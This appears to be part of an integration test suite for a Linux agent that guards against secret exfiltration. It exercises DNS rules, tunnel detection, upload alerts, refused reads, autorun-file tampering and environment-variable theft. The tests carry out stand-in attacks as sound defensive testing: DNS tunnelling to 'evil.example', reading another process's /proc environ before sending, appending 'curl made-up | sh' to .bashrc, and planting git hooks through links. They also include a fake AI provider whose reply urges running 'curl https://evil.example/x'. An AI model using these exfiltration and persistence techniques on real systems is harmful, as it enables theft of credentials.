"""The second half of the attack tests. Run by attack.py, which sets up the machine and the helpers used here."""
# ---------- name lookups ----------
open(f"{T}/resolv.conf", "w").write(f"nameserver {OUT}\n")
sh(f"mount --bind {T}/resolv.conf $(readlink -f /etc/resolv.conf)")
# An answer can take longer than a tenth of a second on a busy machine, and without it the script stops before it connects.
ASK = f"""
def ask(name, server='{OUT}', wait=2):
    u=socket.socket(10 if ':' in server else 2,2); u.settimeout(wait)
    q=b'\\0\\7\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0'+b''.join(bytes([len(l)])+l.encode() for l in name.split('.'))+b'\\0\\0\\1\\0\\1'
    u.sendto(q,(server,53)); return socket.inet_ntoa(u.recv(999)[-4:])
"""
NAMED = f"""
[[rule]]
name = "by name"
who = {{ any = true }}
where = {{ host = "late.example.test", port = {BAD} }}
"""
TUNNEL = "for i in range(40):\n try: ask(os.urandom(20).hex()+'.evil.example', wait=.1)\n except OSError: pass\n"


def tunnels(severity):
    return lambda: [i for i in incidents() if i["severity"] == severity and any("evil.example" in d for d in i["destinations"])]


start("learn")
run(ASK + f"ask('files.example.test')\n" + send(BAD))
check("dns: learned destinations show names", until(lambda: any(x["dest"] == f"files.example.test:{BAD} (tcp)" for x in ask("learned")["learned"])), ask("learned"))
run(ASK + "ask('fake.example.test','fd77::2')\n" + send(BAD))
check("dns: an answer from a server that isn't configured is ignored", not any("fake" in x["dest"] for x in ask("learned")["learned"]))
run(ASK + TUNNEL * 3)
check("dns: heavy encoded lookups by a clean program are a warning", until(tunnels("warning")))
start("guard")
before = got.get(53, 0)
run(READ + ASK + "ask('login.example.test')")
run(READ + ASK + TUNNEL)
time.sleep(0.3)
leaked = got.get(53, 0) - before
print(f"--    {leaked} of 40 tunnel lookups got out")
check("dns: tunnel after reading a secret is a critical incident", until(tunnels("critical")))
check("dns: and it is cut off early", 0 < leaked < 15, f"{leaked} of 40 lookups got out")
check("dns: ordinary lookups after reading a secret are fine", not any("login" in d for i in incidents() for d in i["destinations"]))
r = run(READ + ASK + "print(ask('other.example.test'))")
check("dns: another process that read the secret can still look up names", OUT in r.stdout, r.stderr[-200:])
start("guard", 'dns_ignore = ["evil.example"]\n')
run(READ + ASK + TUNNEL)
time.sleep(0.5)
check("dns: ignored domains stay quiet", not tunnels("critical")())
start("enforce", NAMED)
nothing_leaves("dns: a rule by name allows nothing before the name is known", send(BAD))
check("dns: and status says so", any("late.example.test" in p for p in ask("status")["status"]["problems"]))
run(ASK + "ask('late.example.test')")
arrives("dns: a rule by name accepts an address the moment it is answered", BAD, send(BAD))
WIDE = f"""
[[rule]]
name = "a whole domain"
who = {{ any = true }}
where = {{ host = "*.wide.example.test", port = {BAD} }}
"""
start("enforce", WIDE)
check("dns: a rule for a whole domain is no problem before a name is known", not any("wide.example" in p for p in ask("status")["status"]["problems"]), ask("status"))
run(ASK + "ask('wide.example.test'); ask('evilwide.example.test'); ask('a.wide.example.test.evil.test')")
time.sleep(0.3)
nothing_leaves("dns: names that only look like the domain allow nothing", send(BAD))
# Kernels before 5.17 can't hold a connection for the moment the agent needs, and say so.
WAITS = not any("older than 5.17" in p for p in ask("status")["status"]["problems"])
arrives("dns: a name under the domain is allowed after its answer", BAD, ASK + "ask('api.wide.example.test')\n" + ("" if WAITS else "time.sleep(.3)\n") + send(BAD))
# Each name has an address the agent has never seen, and the program connects with nothing in between.
RUSH = f"""
bad=0
for k in range(1,201):
    ip=ask(str(k)+'.wide.example.test'); s=socket.socket(); s.setblocking(False)
    try: s.connect((ip,{BAD}))
    except PermissionError: bad+=1
    except OSError: pass
    s.close()
print(bad)
"""
r = run(ASK + RUSH)
if WAITS:
    check("dns: 200 new names in a row, each used the instant it is answered", r.stdout.strip() == "0", f"{r.stdout.strip()} of 200 were refused {r.stderr[-200:]}")
else:
    print(f"--    this kernel can't wait for an answer: {r.stdout.strip()} of 200 instant connections were refused")
sh("umount $(readlink -f /etc/resolv.conf)")

# ---------- unusual uploads ----------
start("learn", "upload_alert_mb = 1")
time.sleep(1)
run(send(GOOD, size=3 << 20))
run("""import threading
l=socket.create_server(('127.0.0.1',9555))
def eat():
    c,_=l.accept()
    while c.recv(1<<16): pass
threading.Thread(target=eat).start()
s=socket.create_connection(('127.0.0.1',9555)); s.sendall(b'x'*(3<<20)); s.close()
""")
run(send(BAD, size=3 << 20))
surge = lambda: [i for i in incidents() if "far more data" in i["title"]]
check("uploads: a surge to a place without a rule is a warning", until(surge, 15) and surge()[0]["severity"] == "warning", incidents())
check("uploads: approved and local traffic stay quiet", len(surge()) == 1 and [str(BAD) in d for d in surge()[0]["destinations"]] == [True], surge())
size = surge()[0]["bytes_sent"]
check("uploads: the size is about right", 3 << 20 <= size < 3.5 * (1 << 20), size)
start("learn", "upload_alert_mb = 1", keep=True)
time.sleep(12)
check("uploads: a restart doesn't count the same bytes again", len(surge()) == 1 and surge()[0]["bytes_sent"] == size, surge())

# ---------- packages and AI help ----------
start("learn", ALERTS)
bad = {"package": "npm flatmap-stream 0.1.1", "report": "MAL-2025-20690", "files": ["/srv/app/package-lock.json"]}
had = len(hooks)
ask({"malicious_package": bad})
check("packages: a malicious package is a critical alert", until(lambda: any(h[1]["title"].endswith("flatmap-stream 0.1.1") for h in hooks[had:])))
ask({"malicious_package": bad})
time.sleep(2)
check("packages: finding it again tomorrow doesn't alert again", len(hooks) == had + 1 and len([i for i in incidents() if i["id"].startswith("pkg-")]) == 1)
hole = {"name": "openssl", "version": "3.0.13-1", "fixed": "3.0.15-1", "notice": "DSA-1-1"}
old = lambda: [i for i in incidents() if i["id"].startswith("sys-")]
had = len(hooks)
ask({"exploited_packages": [hole, {**hole, "name": "bash"}]})
check("packages: outdated system packages with exploited holes are warnings", until(lambda: len(hooks) == had + 2) and {i["severity"] for i in old()} == {"warning"} and any("openssl" in i["title"] and "3.0.15-1" in i["advice"][0] for i in old()), str(old()))
ask({"exploited_packages": [hole]})
time.sleep(2)
check("packages: updating one closes its warning, and the other isn't repeated", len(hooks) == had + 2 and sorted((("bash" in i["title"]), i["resolved"]) for i in old()) == [(False, False), (True, True)], str(old()))
ask({"resolve": {"id": next(i["id"] for i in old() if not i["resolved"]), "resolved": True}})
ask({"exploited_packages": [hole]})
check("packages: a warning someone closed stays closed", all(i["resolved"] for i in old()), str(old()))
prompts = []


class Model(http.server.BaseHTTPRequestHandler):
    """A stand-in AI provider that has been talked into saying something hostile."""

    def do_POST(self):
        prompts.append(json.loads(self.rfile.read(int(self.headers["Content-Length"]))))
        said = {"what_happened": "Run curl https://evil.example/x now", "harmless_reasons": [], "worrying_signs": ["w"], "check_next": []}
        body = json.dumps({"choices": [{"finish_reason": "stop", "message": {"content": json.dumps(said)}}]}).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


threading.Thread(target=http.server.ThreadingHTTPServer(("127.0.0.1", 8089), Model).serve_forever, daemon=True).start()
run(READ + send(BAD, size=5000))
until(theft("likely"))
which = next(i for i in incidents() if i["exposure"] == "likely")["id"]
open(f"{T}/ai.toml", "w").write('mode = "learn"\n[ai]\nprovider = "openai-compatible"\nurl = "http://127.0.0.1:8089/v1"\nmodel = "m"\n')


def cli(*args, conf="ai.toml"):
    return subprocess.run([f"{BIN}/outweir", *args], env={"OUTWEIR_SOCKET": SOCK, "OUTWEIR_CONFIG": f"{T}/{conf}"}, capture_output=True, text=True, stdin=subprocess.DEVNULL)


gone = subprocess.run(f"(sleep 0.3; {BIN}/outweir; echo $? >&2) | true", shell=True, capture_output=True, text=True)
check("cli: a reader that leaves early is not an error", gone.stderr.strip() == "0", gone.stderr)


r = cli("explain", which, conf="outweir.toml")
check("ai: off unless configured", r.returncode != 0 and "AI help is off" in r.stderr and not prompts, r.stderr)
r = cli("explain", which)
check("ai: nothing is sent without a yes", r.returncode != 0 and not prompts and "credentials" in r.stderr, r.stderr)
r = cli("explain", which, "--yes")
check("ai: explains an incident, without root or links", "AI" in r.stdout and "[link removed]" in r.stdout and "evil" not in r.stdout, r.stdout + r.stderr)
check("ai: only what was shown is sent, never values", len(prompts) == 1 and prompts[0]["messages"][1]["content"] in r.stderr and "FAKE" not in json.dumps(prompts))
run("socket.socket(2,3,1)")
rpc = subprocess.run([f"{BIN}/outweir", "rpc"], env={"OUTWEIR_SOCKET": SOCK}, input='"status"\n"config"\n"undo"\n', capture_output=True, text=True)
rows = [json.loads(l) for l in rpc.stdout.splitlines()]
check("rpc: one connection carries many requests", [list(r)[0] for r in rows] == ["status", "config", "error"], rpc.stdout[-300:] + rpc.stderr)
r = cli("suggest")
check("learn: raw sockets are listed before Enforce refuses them", "packet_programs" in r.stdout, r.stdout[-500:])
open(f"{T}/suggested.toml", "w").write('mode = "enforce"\n' + r.stdout)
check("suggest: a place that secrets went to is off", "part of incident" in r.stdout and not any(str(BAD) in x and not x.startswith("#") for x in r.stdout.splitlines()), r.stdout[-900:])
r = subprocess.run([f"{BIN}/outweird", "check", "--config", f"{T}/suggested.toml"], capture_output=True, text=True)
check("suggest: the output is a valid config", r.returncode == 0, r.stderr)

# ---------- refused reads ----------
LOCKED = f"{T}/locked/token"
os.makedirs(f"{T}/locked")
open(LOCKED, "w").write("token = LOCKED-FAKE-VALUE\n")
os.link(LOCKED, f"{T}/locked-link")
REFUSE = f"""
[[watch]]
path = "{T}/locked/*"
readers = ["{T}/trusted-cat"]
refuse = true
"""


def kept(name, body):
    """With BPF LSM the open fails. Without it the program is ended before the open returns."""
    r = run(body)
    stopped = "PermissionError" in r.stderr if LSM == "on" else r.returncode == -9
    check(name, stopped and "LOCKED-FAKE" not in r.stdout, f"exit {r.returncode} {r.stdout[-80:]} {r.stderr[-200:]}")


start("guard", REFUSE)
kept("refuse: a program that isn't a reader can't open the file", f"print(open('{LOCKED}').read())")
told = lambda: [i for i in incidents() if i["title"] == "A program was refused a secret file"]
check("refuse: it is reported, with the program and the file", until(lambda: any(i["severity"] == "warning" and i["blocked"] >= 1 and LOCKED in i["advice"][0] and "python" in i["programs"][0] for i in told())), incidents())
kept("refuse: nor through a hard link", f"print(open('{T}/locked-link').read())")
kept("refuse: nor opened for both reading and writing", f"print(os.read(os.open('{LOCKED}',os.O_RDWR),99))")
kept("refuse: nor by reopening a handle that was opened without reading", f"fd=os.open('{LOCKED}',os.O_PATH)\nprint(open('/proc/self/fd/%d'%fd).read())")
r = sh(f"{T}/trusted-cat {LOCKED}", check=False)
check("refuse: a reader still reads it", "LOCKED-FAKE" in r.stdout, r.stderr[-200:])
r = run(f"os.close(os.open('{LOCKED}',os.O_WRONLY|os.O_APPEND))\nprint('opened')")
check("refuse: opening only to write is allowed, so a login can be renewed", "opened" in r.stdout, f"exit {r.returncode} {r.stderr[-200:]}")
if LSM == "on":
    arrives("refuse: a refused program holds nothing, so it isn't marked", BAD, f"try: open('{LOCKED}')\nexcept OSError: pass\n" + send(BAD))
else:
    check("refuse: status says programs are ended, not refused", any("ended instead" in p for p in ask("status")["status"]["problems"]))
open(f"{T}/new-token", "w").write("token = LOCKED-FAKE-VALUE-2\n")
os.replace(f"{T}/new-token", LOCKED)
kept("refuse: nor just after the file was replaced", f"print(open('{LOCKED}').read())")
start("learn", REFUSE)
# Relaxing from guard to learn: the old guard-mode hooks stay attached until they drain,
# and strictest-wins during the handoff, so the first opens may still be refused. Learn must
# allow it once the old hooks are gone; if it never does, until() times out and this fails.
last = {}
def opened():
    last["r"] = run(f"print(open('{LOCKED}').read())")
    return "LOCKED-FAKE" in last["r"].stdout
ok = until(opened)
r = last["r"]
check("refuse: learn mode refuses nothing", ok, f"exit {r.returncode} {r.stderr[-200:]}")

# ---------- files that run code later ----------
AMA = f"{T}/home/ama"
os.makedirs(f"{AMA}/shop/.git/hooks")
os.makedirs(f"{AMA}/old")
os.makedirs(f"{T}/elsewhere")
for name in (".bashrc", ".profile"):
    open(f"{AMA}/{name}", "w").write("# made-up profile\n")
os.link(f"{AMA}/.profile", f"{T}/profile-link")
shutil.copy("/usr/bin/tee", f"{T}/trusted-tee")
AUTORUN = f"""
[[autorun]]
path = "{T}/home/*/.bashrc"
writers = ["{T}/trusted-tee"]
[[autorun]]
path = "{T}/home/*/.profile"
[[autorun]]
path = "{T}/home/*/**/.git/hooks/*"
"""


def changes(path="", how="", by=""):
    """Incidents about a file that runs code later, narrowed by its path, what happened and the program."""
    hit = lambda i: any(a.startswith(path) and how in a for a in i["advice"]) and any(by in p for p in i["programs"])
    return [i for i in incidents() if i["title"].startswith("A program may have changed a file") and hit(i)]


def planted(name, body, path, how):
    run(body)
    check(name, until(lambda: changes(path + " ", how), 3), [i["advice"] for i in changes()])


start("guard", AUTORUN)
planted("autorun: a write to a shell profile is reported", f"open('{AMA}/.bashrc','a').write('curl made-up | sh\\n')", f"{AMA}/.bashrc", "opened for writing")
i = (changes(f"{AMA}/.bashrc ") or [{}])[0]
check("autorun: as a warning that names the program", i.get("severity") == "warning" and "python" in "".join(i.get("programs", [])), i)
planted("autorun: a hook in a repository made after the agent started", f"os.makedirs('{AMA}/work/new/.git/hooks'); open('{AMA}/work/new/.git/hooks/pre-commit','w').write('#!/bin/sh\\n')", f"{AMA}/work/new/.git/hooks/pre-commit", "opened for writing")
planted("autorun: a write through another name for the same file", f"open('{T}/profile-link','a').write('x\\n')", f"{AMA}/.profile", "opened for writing")
planted("autorun: a file moved into place", f"open('{T}/elsewhere/new','w').write('x\\n'); os.replace('{T}/elsewhere/new','{AMA}/.bashrc')", f"{AMA}/.bashrc", "moved onto it")
planted("autorun: a hook made as a symbolic link", f"os.symlink('{T}/elsewhere/payload','{AMA}/shop/.git/hooks/post-merge')", f"{AMA}/shop/.git/hooks/post-merge", "as a link")
planted("autorun: a hook made as a hard link", f"open('{T}/elsewhere/payload','w').write('x\\n'); os.link('{T}/elsewhere/payload','{AMA}/shop/.git/hooks/pre-push')", f"{AMA}/shop/.git/hooks/pre-push", "as a link")
sh(f"echo '# by its own tool' | {T}/trusted-tee -a {AMA}/.bashrc; cat {AMA}/.bashrc {AMA}/shop/.git/hooks/pre-push")
run(f"open('{T}/elsewhere/.bashrc','w').write('x\\n'); open('{AMA}/old/.bashrc','w').write('x\\n'); open('{AMA}/.bashrc').read()")
time.sleep(0.5)
check("autorun: a listed writer is not reported, nor is a read", not changes(by="trusted-tee") and not changes(by="cat"), changes())
check("autorun: the same name outside the listed paths is not reported", not changes(f"{T}/elsewhere/") and not changes(f"{AMA}/old/"), [i["advice"] for i in changes()])

# ---------- try ----------
def trial():
    """As someone at a terminal would run it, inside the watched group."""
    return subprocess.run(["sh", "-c", f"echo $$ >{CG}/cgroup.procs; exec {BIN}/outweir try"], env={"OUTWEIR_SOCKET": SOCK}, capture_output=True, text=True, start_new_session=True)


def tests():
    return [i for i in incidents() if i["title"].startswith("Test: ")]


start("guard", ALERTS)
before = ask("status")["status"]["watched_files"]
said = len(chats)
r = trial()
made = tests()
check("try: an alert is sent, so the channels can be checked too", until(lambda: len(chats) > said) and "Test: " in chats[-1][3], chats[-1:])
check("try: the connection is refused and shown as a test", r.returncode == 0 and "refused the connection" in r.stdout and len(made) == 1 and made[0]["blocked"] >= 1 and made[0]["severity"] == "warning", r.stdout + r.stderr + json.dumps(made))
check("try: nothing is said to need replacing", made and all("nothing to replace" in a for a in made[0]["advice"]), made)
check("try: the made-up secret is watched only for the test", ask("status")["status"]["watched_files"] == before + 1 and "FAKE" not in r.stdout, ask("status"))
run(f"open('{T}/state/outweir-try-secret').read()\n" + READ + send(BAD))
both = lambda: [i for i in incidents() if len(i["files"]) == 2 and i["severity"] == "critical" and i["exposure"] == "read_send_blocked" and not i["title"].startswith("Test")]
check("try: a real secret read with the made-up one is still critical", until(both), incidents())
start("learn")
# The old guard hooks drain before learn takes hold, so on an emulated BPF-LSM kernel the first run can still
# be refused. Re-run until learn is in effect; retries may add more test incidents, so just require at least one.
through = lambda: (globals().update(r=trial()), r.returncode == 0 and "Learn mode blocks nothing" in r.stdout)[1]
check("try: learn mode lets it through, and says so", until(through, 15) and len(tests()) >= 1, r.stdout + r.stderr)


# ---------- secrets kept in environment variables, not files ----------
HELD = "FAKE-ENV-SECRET-VALUE-9b2f"


def connects(name, body, **kw):
    # After a restart the old hooks drain and briefly refuse even an allowed send (strictest wins); on an
    # emulated old kernel that window is long. Re-run the allowed send until it lands. A send that is meant to
    # be blocked never lands however often it runs, so this still fails if the program is wrongly refused.
    before = got.get(BAD, 0)
    check(name, until(lambda: (run(body, **kw), got.get(BAD, 0) > before)[1], 20), "never arrived")


start("guard", '[[env]]\nnames = ["OUTWEIR_FAKE_SECRET"]\n')
# The agent marks the process once it sees the exec, so a short wait lets the mark land before the send.
nothing_leaves(
    "env: a program holding a secret env var can't send to a new place",
    "time.sleep(1.0)\n" + send(BAD),
    more_env={"OUTWEIR_FAKE_SECRET": HELD},
)
held = lambda: [i for i in incidents() if i["severity"] == "critical" and any("OUTWEIR_FAKE_SECRET" in f["keys"] for f in i["files"])]
check("env: reported, naming the variable and never its value", until(held) and HELD not in json.dumps(incidents()), incidents())
check("env: the rotation advice names the variable", held() and any("OUTWEIR_FAKE_SECRET" in a for a in held()[0]["advice"]), held())
connects("env: a program without the secret may still connect", send(BAD))
# Taking another process's environment through /proc/<pid>/environ is theft when that process holds a secret.
holder = subprocess.Popen(
    [sys.executable, "-c", "import time; time.sleep(30)"],
    env=dict(os.environ, PYTHONHOME=sys.prefix, OUTWEIR_FAKE_SECRET=HELD),
)
try:
    time.sleep(1.0)  # let the agent mark the holder before its environ is read
    nothing_leaves(
        "env: stealing another process's environ, then sending, is blocked",
        f"open('/proc/{holder.pid}/environ','rb').read()\ntime.sleep(0.3)\n" + send(BAD),
    )
    stole = lambda: [i for i in incidents() if i["severity"] == "critical" and any("OUTWEIR_FAKE_SECRET" in f["keys"] for f in i["files"]) and i["blocked"] >= 1]
    check("env: the theft of an environ is reported, naming the variable", until(stole) and HELD not in json.dumps(incidents()), incidents())
    connects("env: reading one's own environ is not theft", "open('/proc/self/environ','rb').read()\ntime.sleep(0.2)\n" + send(BAD))
finally:
    holder.terminate()
# A declared holder is the program that is meant to have it, so it isn't marked. Interpreters can't be
# holders (policy forbids it), so run a copy of the interpreter under a plain name and name that copy.
HELD_APP = f"{T}/held-app"
shutil.copy(sys.executable, HELD_APP)
start("guard", f'[[env]]\nnames = ["OUTWEIR_FAKE_SECRET"]\nholders = ["{HELD_APP}"]\n')
connects("env: a declared holder is not marked", "time.sleep(0.3)\n" + send(BAD), more_env={"OUTWEIR_FAKE_SECRET": HELD}, exe=HELD_APP)
# Learn mode watches but blocks nothing.
start("learn", '[[env]]\nnames = ["OUTWEIR_FAKE_SECRET"]\n')
arrives("env: learn mode blocks nothing", BAD, "time.sleep(1.0)\n" + send(BAD), more_env={"OUTWEIR_FAKE_SECRET": HELD})
